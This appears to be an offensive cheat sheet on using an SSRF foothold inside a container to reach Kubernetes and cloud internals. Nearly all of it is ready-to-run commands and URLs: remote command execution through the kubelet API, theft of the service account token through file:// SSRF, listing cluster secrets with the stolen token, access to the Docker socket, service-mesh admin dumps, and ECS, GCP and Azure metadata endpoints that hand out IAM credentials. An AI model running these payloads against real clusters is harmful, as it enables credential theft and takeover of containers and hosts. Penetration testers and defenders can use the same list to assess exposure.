# Kubernetes / container pivoting via SSRF

Once the SSRF vantage point is inside a container in a cloud-native environment, these are the
high-value internal targets — reachable to the container even though they're invisible from the
outside world.

## Service account token theft

```bash
# 1. Kubelet API (often unauthenticated or weakly authenticated)
curl http://127.0.0.1:10250/pods        # List all pods on node
curl http://127.0.0.1:10250/run/<namespace>/<pod>/<container> -d "cmd=id"  # Execute commands
curl http://127.0.0.1:10255/pods        # Read-only port (legacy, often still open)

# 2. Extract the service account token (via a file:// SSRF primitive, or directly on-host)
curl file:///var/run/secrets/kubernetes.io/serviceaccount/token
# Or through the app's SSRF sink:
# http://vulnerable-app?url=file:///var/run/secrets/kubernetes.io/serviceaccount/token

# 3. Use the token against the Kubernetes API
TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token)
curl -H "Authorization: Bearer $TOKEN" \
     https://kubernetes.default.svc/api/v1/namespaces/default/pods

# 4. List secrets (if the service account's RBAC allows it)
curl -H "Authorization: Bearer $TOKEN" \
     https://kubernetes.default.svc/api/v1/namespaces/default/secrets
```

## Service mesh admin/metadata exposure

**Istio/Envoy:**
```
http://127.0.0.1:15000/config_dump      # Full mesh configuration, certificates, endpoints
http://127.0.0.1:15000/clusters         # Upstream services and health
http://127.0.0.1:15000/stats            # Detailed metrics
http://127.0.0.1:15000/certs            # TLS certificates
http://127.0.0.1:15001/                 # Envoy admin on alternative port
http://127.0.0.1:8080/debug/endpointz   # Pilot discovery — service endpoints
http://127.0.0.1:8080/debug/configz     # Pilot discovery — configuration
```

**Linkerd:**
```
http://127.0.0.1:4191/metrics           # Prometheus metrics (leaks service topology)
http://127.0.0.1:4191/ready             # Readiness endpoint
http://127.0.0.1:4140/                  # Inbound proxy admin
```

**Consul Connect:**
```
http://127.0.0.1:8500/v1/agent/self         # Agent configuration
http://127.0.0.1:8500/v1/catalog/services   # Service catalog
```

## Container runtime socket exposure

If the SSRF sink (or a chained gadget) can address a Unix socket, this is effectively
node/host-level container control:

```bash
# Docker socket (common when mounted into CI/CD containers)
curl --unix-socket /var/run/docker.sock http://localhost/v1.40/containers/json
# Via an app's SSRF sink that supports unix sockets:
# http://vulnerable-app?url=unix:///var/run/docker.sock:/v1.40/containers/json

# containerd socket
unix:///run/containerd/containerd.sock

# CRI-O socket
unix:///var/run/crio/crio.sock
```

## Container-platform metadata services

```
# ECS Task Metadata (AWS ECS/Fargate)
http://169.254.170.2/v2/metadata        # Task metadata
http://169.254.170.2/v2/credentials     # IAM credentials for the task role
http://169.254.170.2/v2/stats           # Task stats
http://169.254.170.2/v3/                # v3 endpoint

# GCP Cloud Run
http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token
# Requires header: Metadata-Flavor: Google

# Azure Container Instances
http://169.254.169.254/metadata/instance?api-version=2021-02-01
# Requires header: Metadata: true
```

## Cluster-internal dashboards

Typically only reachable via internal cluster DNS (`*.svc.cluster.local`), which the SSRF
vantage point can resolve even though the outside world can't:

```
http://kubernetes-dashboard.kube-system.svc.cluster.local
http://prometheus.monitoring.svc.cluster.local:9090/api/v1/query?query=up
http://grafana.monitoring.svc.cluster.local:3000
http://argocd-server.argocd.svc.cluster.local
http://rancher.cattle-system.svc.cluster.local
```
